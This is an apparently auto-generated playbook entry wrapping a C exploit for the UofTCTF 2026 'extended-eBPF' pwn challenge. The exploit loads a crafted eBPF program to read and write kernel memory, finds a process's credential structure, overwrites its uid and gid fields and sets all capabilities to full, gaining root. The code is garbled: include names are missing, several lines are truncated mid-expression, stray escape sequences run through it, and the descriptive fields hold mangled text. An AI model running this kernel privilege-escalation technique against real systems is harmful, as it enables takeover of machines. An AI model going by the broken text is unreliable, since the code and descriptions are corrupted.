# solve

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3CE2E167242F3EF9`
> Repository: quocbao210/UofTCTF-2026-WriteUp
> Original path: UofTCTF/Pwn/extended-eBPF/solve/exploit.c
> Source: https://github.com/quocbao210/UofTCTF-2026-WriteUp/blob/2fa6a29f1e60a85bdb174d9b7f10e5648166675d/UofTCTF/Pwn/extended-eBPF/solve/exploit.c
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** UofTCTF
**Difficulty:** 

## Description

define _GNU_SOURCE include  include  include  include  include  include  include  include  include  include  include  include

## Concept

define _GNU_SOURCE include  include  include  include  include  include  include  include  include  include  include  include

## Objective

Use the documented solve script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- solve
- binary_exploitation

## Tools

radare2

## Phases

### analysis: Review the documented script

define _GNU_SOURCE include  include  include  include  include  include  include  include  include  include  include  include

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solve

Run the documented solve script with challenge-specific values.

```c
#define _GNU_SOURCE
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 

// Minimal eBPF encoding (uapi/linux/bpf.h compatible enough for our needs)
struct bpf_insn_u64 {
    uint8_t code;
    uint8_t dst_src;
    int16_t off;
    int32_t imm;
} __attribute__((packed));

static inline struct bpf_insn_u64 insn(uint8_t code, uint8_t dst, uint8_t src, int16_t off, int32_t imm) {
    return (struct bpf_insn_u64){.code = code, .dst_src = (uint8_t)((dst & 0xF) | ((src & 0xF)  INT16_MAX) {
        fprintf(stderr, "jump delta out of range: %" PRId64 "\n", delta);
        exit(1);
    }
    prog[jmp_idx].off = (int16_t)delta;
}

static void make_exps(uint64_t sum, size_t nterms, uint8_t *out_exps) {
    uint8_t exps[256];
    size_t len = 0;
    for (int b = 0; b  exps[idx])
                idx = i;
        }
        if (exps[idx] == 0) {
            fprintf(stderr, "cannot split further (sum=%" PRIu64 ", len=%zu)\n", sum, len);
            exit(1);
        }
        uint8_t v = (uint8_t)(exps[idx] - 1);
        exps[idx] = v;
        exps[len++] = v;
    }
    // We rely on popcount(sum) op = op;
    pkt->sign = (offset exps);
    pkt->write_val = write_val;
}

int main(void) {
    // Create array map with 1 entry and 4096-byte value for page transfers.
    union bpf_attr attr;
    memset(&attr, 0, sizeof(attr));
    attr.map_create.map_type = BPF_MAP_TYPE_ARRAY;
    attr.map_create.key_size = 4;
    attr.map_create.value_size = PAGE_SZ;
    attr.map_create.max_entries = 1;
    int map_fd = bpf_syscall(BPF_MAP_CREATE, &attr, sizeof(attr));
    if (map_fd  1000000) {
        fprintf(stderr, "prog too big: %zu insns\\n", len);
        return 1;
    }

    // Load program
    static char log_buf[1 << 16];
    memset(&attr, 0, sizeof(attr));
    attr.prog_load.prog_type = BPF_PROG_TYPE_SOCKET_FILTER;
    attr.prog_load.insn_cnt = (uint32_t)len;
    attr.prog_load.insns = (uint64_t)(uintptr_t)prog;
    static const char license[] = "GPL";
    attr.prog_load.license = (uint64_t)(uintptr_t)license;
    attr.prog_load.log_level = 1;
    attr.prog_load.log_size = sizeof(log_buf);
    attr.prog_load.log_buf = (uint64_t)(uintptr_t)log_buf;

    int prog_fd = bpf_syscall(BPF_PROG_LOAD, &attr, sizeof(attr));
    if (prog_fd < 0) {
        fprintf(stderr, "bpf(prog_load) failed: %s\\n", strerror(errno));\n\
        write(2, log_buf, strnlen(log_buf, sizeof(log_buf)));\n\
        write(2, \"\\n\", 1);\n\
        return 1;\n\
    }

    // Attach program to socket fds[1]
    if (setsockopt(fds[1], SOL_SOCKET, SO_ATTACH_BPF, &prog_fd, sizeof(prog_fd)) != 0)
        die("setsockopt(SO_ATTACH_BPF)");

    uint8_t page[PAGE_SZ];
    struct ctrl_pkt pkt;

    // Pattern: 8x uid/gid fields == 1000 (0x3e8)
    uint8_t pat[32];
    for (int i = 0; i < 8; i++) {
        uint32_t v = 1000;\n\
        memcpy(pat + i * 4, &v, 4);\n\
    }

    // Scan +/- RANGE around base in page steps
    const int64_t RANGE = 32LL * 1024 * 1024; // 32MB each direction
    const int64_t STEP = PAGE_SZ;

    uint32_t key0 = 0;
    static uint8_t map_out[PAGE_SZ];

    for (int64_t delta = 0; delta <= RANGE; delta += STEP) {
        for (int s = 0; s < 2; s++) {
            int64_t off = (s == 0) ? delta : -delta;
            if (off == 0 && s == 1)
                continue;

            build_pkt(&pkt, 0, off, 0);\n\
            if (write(fds[0], &pkt, sizeof(pkt)) != (ssize_t)sizeof(pkt))\n\
                die(\"write(trigger)\");\n\
\n\
            // lookup map value into map_out\n\
            memset(&attr, 0, sizeof(attr));\n\
            attr.map_elem.map_fd = (uint32_t)map_fd;\n\
            attr.map_elem.key = (uint64_t)(uintptr_t)&key0;\n\
            attr.map_elem.value = (uint64_t)(uintptr_t)map_out;\n\
            if (bpf_syscall(BPF_MAP_LOOKUP_ELEM, &attr, sizeof(attr)) != 0)\n\
                die(\"bpf(map_lookup)\");\n\
\n\
            // search for cred uid/gid pattern\n\
            for (size_t pos = 0; pos + sizeof(pat) <= PAGE_SZ; pos++) {\n\
                if (memcmp(map_out + pos, pat, sizeof(pat)) != 0)\n\
                    continue;\n\
\n\
                int64_t uid_off = off + (int64_t)pos;\n\
                int64_t cred_start_off = uid_off - 8;\n\
\n\
                // Patch IDs (4 qwords)\n\
                for (int i = 0; i < 4; i++) {\n\
                    build_pkt(&pkt, 1, uid_off + (int64_t)(i * 8), 0);\n\
                    if (write(fds[0], &pkt, sizeof(pkt)) != (ssize_t)sizeof(pkt))\n\
                        die(\"write(patch ids)\");\n\
                }\n\
                // Patch caps: set everything to all 1s for safety\n\
                const uint64_t ALL = 0xffffffffffffffffULL;\n\
                int64_t cap_inh = cred_start_off + 48;\n\
                int64_t cap_perm = cred_start_off + 56;\n\
                int64_t cap_eff = cred_start_off + 64;\n\
                int64_t cap_bset = cred_start_off + 72;\n\
                int64_t cap_amb = cred_start_off + 80;\n\
                int64_t cap_offs[] = {cap_inh, cap_perm, cap_eff, cap_bset, cap_amb};\n\
                for (size_t i = 0; i < sizeof(cap_offs) / sizeof(cap_offs[0]); i++) {\n\
                    build_pkt(&pkt, 1, cap_offs[i], ALL);\n\
                    if (write(fds[0], &pkt, sizeof(pkt)) != (ssize_t)sizeof(pkt))\n\
                        die(\"write(patch caps)\");\n\
                }\n\
\n\
                if (try_read_flag())\n\
                    return 0;\n\
            }\n\
        }\n\
    }\n\
\n\
    fprintf(stderr, \"failed to find/patch creds in scan window\\n\");\n\
    return 1;\n\
}\n+
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `quocbao210/UofTCTF-2026-WriteUp`
- Path: `UofTCTF/Pwn/extended-eBPF/solve/exploit.c`
- Commit: `2fa6a29f1e60a85bdb174d9b7f10e5648166675d`
- URL: https://github.com/quocbao210/UofTCTF-2026-WriteUp/blob/2fa6a29f1e60a85bdb174d9b7f10e5648166675d/UofTCTF/Pwn/extended-eBPF/solve/exploit.c

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
